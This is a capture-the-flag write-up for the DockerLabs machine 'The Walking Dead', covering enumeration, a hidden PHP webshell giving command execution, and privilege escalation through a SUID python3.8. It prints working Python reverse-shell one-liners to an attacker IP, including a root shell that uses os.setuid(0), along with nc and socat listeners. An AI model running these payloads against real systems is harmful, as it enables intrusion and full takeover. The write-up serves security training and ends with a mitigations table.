# 🧟 The Walking Dead — CTF | DockerLabs

> _"Survive... if you can."_

Writeup for the vulnerable machine **The Walking Dead** from [DockerLabs](https://dockerlabs.es/). Full walkthrough from initial reconnaissance to **root**.

|  |  |
|---|---|
| **Platform** | DockerLabs |
| **Difficulty** | Easy |
| **Techniques** | Web enumeration · Hidden source-code link · Webshell / RCE · Reverse shell · SUID privesc |
| **Target IP** | `172.17.0.2` |
| **Attacker IP** | `172.17.0.1` |

* * *

## 📑 Table of Contents

1. [Reconnaissance](#-1-reconnaissance)
2. [Web enumeration](#-2-web-enumeration)
3. [Exploitation — Hidden webshell](#-3-exploitation--hidden-webshell)
4. [Interactive shell (www-data)](#-4-interactive-shell-www-data)
5. [Privilege escalation — SUID python3.8](#-5-privilege-escalation--suid-python38)
6. [Attack chain summary](#-attack-chain-summary)
7. [Mitigations](#-mitigations)
8. [References](#-references)

* * *

## 🔍 1. Reconnaissance

We start with a service scan of the target.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap scan](assets/01-nmap.png)

Two ports are open:

- **22/tcp** — OpenSSH 8.2p1 (Ubuntu)
- **80/tcp** — Apache 2.4.41, page title `The Walking Dead - CTF`

With no SSH credentials yet, the web server is our way in.

* * *

## 🌐 2. Web enumeration

We fuzz the web root for directories and files.

```bash
ffuf -u http://172.17.0.2/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt
```

![ffuf directory fuzzing](assets/02-ffuf-dirs.png)

This finds a `hidden` directory and `server-status`. But the real entry point is hiding in plain sight.

### 🕵 The key: the page source

Opening the main page (the themed *"Survive... if you can."* screen) and inspecting the HTML reveals a link the page never renders visibly:

```html
<p class="hidden-link"><a href="hidden/.shell.php">Access Panel</a></p>
```

![hidden link in page source](assets/03-source-shell-link.png)

A dotfile `.shell.php` inside `hidden/` — referenced straight from the source, which is why directory fuzzing alone wouldn't reveal it.

* * *

## 💥 3. Exploitation — Hidden webshell

`.shell.php` takes a `cmd` parameter and runs it on the server. We confirm remote code execution:

```
http://172.17.0.2/hidden/.shell.php?cmd=id
```

![RCE as www-data](assets/04-rce-id.png)

`uid=33(www-data)` — RCE confirmed. A quick look at the home directory:

```
http://172.17.0.2/hidden/.shell.php?cmd=ls /home/www-data
```

![listing www-data home](assets/05-ls-hijack.png)

### Preparing the reverse shell

The webshell is clumsy, so we go for a proper reverse shell. The bash `/dev/tcp` one-liner didn't fire, but Python is available on the box:

```python
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("172.17.0.1",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'
```

![reverse shell payloads](assets/06-revshell-payloads.png)

### Listening and firing the payload

We start a listener, then pass the Python payload through `.shell.php?cmd=...`:

```bash
nc -lvnp 4444
```

![firing the reverse shell](assets/07-revshell-fire.png)

* * *

## 🐚 4. Interactive shell (www-data)

The listener catches the connection. We stabilise the TTY:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, then:
stty raw -echo; fg
# then:
export TERM=xterm
```

![www-data shell caught](assets/08-shell-caught.png)

We're in as **`www-data`**.

* * *

## 👑 5. Privilege escalation — SUID python3.8

We hunt for SUID binaries.

```bash
find / -perm -4000 2>/dev/null
```

![SUID hunt](assets/09-suid-find.png)

Everything is standard Debian **except `/usr/bin/python3.8`**, which has the SUID bit set — the planted vector. ([GTFOBins: SUID python](https://gtfobins.github.io/gtfobins/python/#suid))

### 🪤 The red herring

Before using it, we clear the obvious bait. There's a `hijack.py` in the home directory that just runs `/usr/local/bin/wwwdata_vuln` then spawns bash:

![hijack.py red herring](assets/10-hijack-redherring.png)

`wwwdata_vuln` is **not** SUID — it's root-owned but runs as whoever executes it, so it just drops another www-data shell. The scary name and the root-owned file are bait. We drop this path.

> ⚠ **Important detail:** SUID Python gives you *effective* root, but a spawned shell drops the privilege back to your real UID unless you reclaim it with `os.setuid(0)` **first**. Skip it and you land back as `www-data`.

### Getting root

We build the payload as a root reverse shell (fed to a `socat` listener for a clean TTY). The binary **must** be `/usr/bin/python3.8` and the payload **must** include `os.setuid(0)`:

```python
/usr/bin/python3.8 -c 'import sys,socket,os,pty;os.setuid(0);s=socket.socket();s.connect(("172.17.0.1",12345));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn("/bin/sh")'
```

```bash
# listener (clean TTY)
socat file:/dev/tty,raw,echo=0 tcp-listen:12345
```

![root shell via SUID python](assets/13-root.png)

```
# whoami
root
```

🎉 **We are root!** Machine compromised.

* * *

## 🧩 Attack chain summary

```
Web enum  ──►  hidden/.shell.php (source)  ──►  ?cmd= RCE (www-data)
                                                      │
                                                      ▼
                            Python reverse shell  ──►  www-data TTY
                                                      │
                                                      ▼
                        SUID python3.8 + os.setuid(0)  ──►  🏁 ROOT
```

* * *

## 🛡 Mitigations

| Flaw | Recommendation |
|---|---|
| Webshell left on the server (`.shell.php`) | Never ship debug/exec endpoints to production; remove backdoors |
| Secret link exposed in page source | Don't rely on "hidden" HTML links for access control (security through obscurity) |
| `cmd` passed straight to the shell | Never pass user input to a shell; validate and avoid `system()`-style calls |
| SUID bit on the Python interpreter | Never set SUID on interpreters/shells; audit SUID binaries regularly |
| Over-privileged `www-data` | Apply least privilege; the web user should not reach an escalation path |

* * *

## 📚 References

- [GTFOBins — python (SUID)](https://gtfobins.github.io/gtfobins/python/#suid)
- [DockerLabs](https://dockerlabs.es/)
